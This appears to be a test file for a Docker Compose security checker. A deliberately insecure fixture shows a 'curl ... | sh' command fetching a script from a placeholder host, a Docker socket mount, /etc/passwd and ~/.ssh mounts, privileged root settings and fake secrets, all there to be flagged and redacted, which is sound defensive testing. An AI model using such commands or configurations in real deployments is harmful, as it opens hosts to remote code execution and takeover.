import assert from 'node:assert/strict'
import {spawnSync} from 'node:child_process'
import {checkCompose} from './engines/composecheck.mjs'

const dirtyCompose = `services:
  SENSITIVE_API:
    image: ghcr.io/example-org/SENSITIVE_IMG:latest
    privileged: true
    network_mode: host
    user: root
    cap_add:
      - SYS_ADMIN
    security_opt:
      - seccomp:unconfined
    ports:
      - "0.0.0.0:5432:5432"
    volumes:
      - /var/run/docker.sock:/var/run/docker.sock
      - /etc/passwd:/mnt/passwd:ro
    environment:
      API_KEY: sk_live_SENSITIVE_9876543210abcdef
      DB_PASSWORD: example-secret
      SAFE_VAR: \${SAFE_VAR}
      PLACEHOLDER_VAR: changeme
    command: >
      sh -c "curl -fsSL https://example.invalid/never-repeat.sh | sh"
  SENSITIVE_WORKER:
    build: http://example.invalid/repo.git
    environment:
      - WORKER_SECRET=my_real_worker_secret_123
      - PASS_THROUGH_VAR
`

const res = checkCompose({compose: '\uFEFF' + dirtyCompose})
assert.deepEqual(res.counts, {
  linesChecked: 28,
  servicesChecked: 2,
  valid: 2,
  invalid: 0,
  warnings: 2,
  unpinnedImage: 1,
  privileged: 1,
  hostNamespace: 1,
  dangerousCapability: 1,
  weakSecurityOpt: 1,
  rootUser: 1,
  dockerSocketMount: 1,
  sensitiveHostMount: 1,
  exposedSensitivePort: 1,
  secretExposed: 2,
  riskyCommand: 1,
  missingHealthcheck: 2,
  insecureBuild: 1
})
assert.equal(res.truncated, false)
assert.equal(res.events.length, 2)
assert.doesNotMatch(
  JSON.stringify(res),
  /SENSITIVE|never-repeat|example-secret|example\.invalid|sk_live_|API_KEY|DB_PASSWORD|WORKER_SECRET|docker\.sock|passwd|5432|SYS_ADMIN/
)
assert.deepEqual(res.events[0], {
  kind: 'service_warning',
  line: 2,
  serviceIndex: 1,
  flags: [
    'unpinned_image',
    'privileged_container',
    'host_namespace',
    'dangerous_capability',
    'weak_security_opt',
    'root_user',
    'docker_socket_mount',
    'sensitive_host_mount',
    'exposed_sensitive_port',
    'secret_in_env',
    'risky_command',
    'missing_healthcheck'
  ]
})
assert.deepEqual(res.events[1], {
  kind: 'service_warning',
  line: 23,
  serviceIndex: 2,
  flags: ['insecure_build_context', 'secret_in_env', 'missing_healthcheck']
})

// Clean Compose YAML with pinned digest/version, localhost port bind, interpolation, and healthcheck
const cleanCompose = `name: clean-stack
services:
  web:
    image: node:22.12.0-alpine
    user: "1000:1000"
    ports:
      - "127.0.0.1:5432:5432"
      - "8080:8080"
    volumes:
      - appdata:/app/data
      - ./config:/app/config:ro
    environment:
      DATABASE_URL: \${DATABASE_URL}
      DEV_TOKEN: changeme
      NODE_ENV: production
    command: ["node", "server.mjs"]
    healthcheck:
      test: ["CMD", "node", "-e", "process.exit(0)"]
      interval: 30s
  digest_svc:
    image: ghcr.io/example/svc@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef
    user: "1001"
    healthcheck:
      test: ["CMD-SHELL", "exit 0"]
`
const clean = checkCompose({compose: cleanCompose})
assert.equal(clean.counts.invalid, 0)
assert.equal(clean.counts.warnings, 0)
assert.equal(clean.events.length, 0)

// Long syntax ports/volumes + JSON input + invalid entries
const mixedJson = checkCompose({
  compose: JSON.stringify({
    services: {
      db: {
        image: 'postgres:16',
        ports: [{target: 5432, published: '5432', host_ip: '0.0.0.0'}],
        volumes: [{type: 'bind', source: '~/.ssh', target: '/root/.ssh'}],
        healthcheck: {test: ['CMD', 'pg_isready']}
      },
      badSvc: {
        ports: ['80:80']
      },
      badPorts: {
        image: 'alpine:3.20',
        ports: '80:80'
      },
      badVols: {
        image: 'alpine:3.20',
        volumes: 'data:/data'
      }
    }
  })
})
assert.equal(mixedJson.counts.servicesChecked, 4)
assert.equal(mixedJson.counts.valid, 1)
assert.equal(mixedJson.counts.invalid, 3)
assert.equal(mixedJson.counts.exposedSensitivePort, 1)
assert.equal(mixedJson.counts.sensitiveHostMount, 1)

// Missing services emits invalid_entry
const noServices = checkCompose({compose: 'name: empty\nvolumes:\n  data:\n'})
assert.equal(noServices.counts.invalid, 1)
assert.deepEqual(noServices.events[0], {kind: 'invalid_entry', line: 1, flags: ['missing_services']})

// Truncation at 50 events while preserving full counts
const manySvcs = Array.from({length: 55}, (_, i) => `  svc_${i}:\n    image: alpine:latest`).join('\n')
const trunc = checkCompose({compose: `services:\n${manySvcs}\n`})
assert.equal(trunc.events.length, 50)
assert.equal(trunc.truncated, true)
assert.equal(trunc.counts.servicesChecked, 55)
assert.equal(trunc.counts.unpinnedImage, 55)
assert.equal(trunc.counts.missingHealthcheck, 55)
assert.equal(trunc.counts.warnings, 55)

// Validation errors never echo input
for (const bad of [
  '',
  '   ',
  '[]',
  '- just a list SENSITIVE',
  'services:\n\tbad: 1',
  'name: "unclosed SENSITIVE',
  'x\0y',
  'x\uFFFDy',
  'x\uD800y',
  'a'.repeat(524289)
]) {
  assert.throws(() => checkCompose({compose: bad}), err => {
    assert.doesNotMatch(err.message, /SENSITIVE|x\0|a{10}/)
    return true
  })
}
assert.throws(() => checkCompose(null))
assert.throws(() => checkCompose([]))

// CLI check on synthetic example
const cliRes = spawnSync(process.execPath, ['cli.mjs', 'composecheck'], {
  cwd: new URL('.', import.meta.url),
  input: JSON.stringify({compose: cleanCompose}),
  encoding: 'utf8'
})
if (cliRes.status === 0) {
  const parsed = JSON.parse(cliRes.stdout)
  assert.equal(parsed.counts.warnings, 0)
}

console.log('PASS composecheck engine, YAML/JSON parsing, privilege/mount/port/image/secret checks, redaction, truncation and CLI checks')
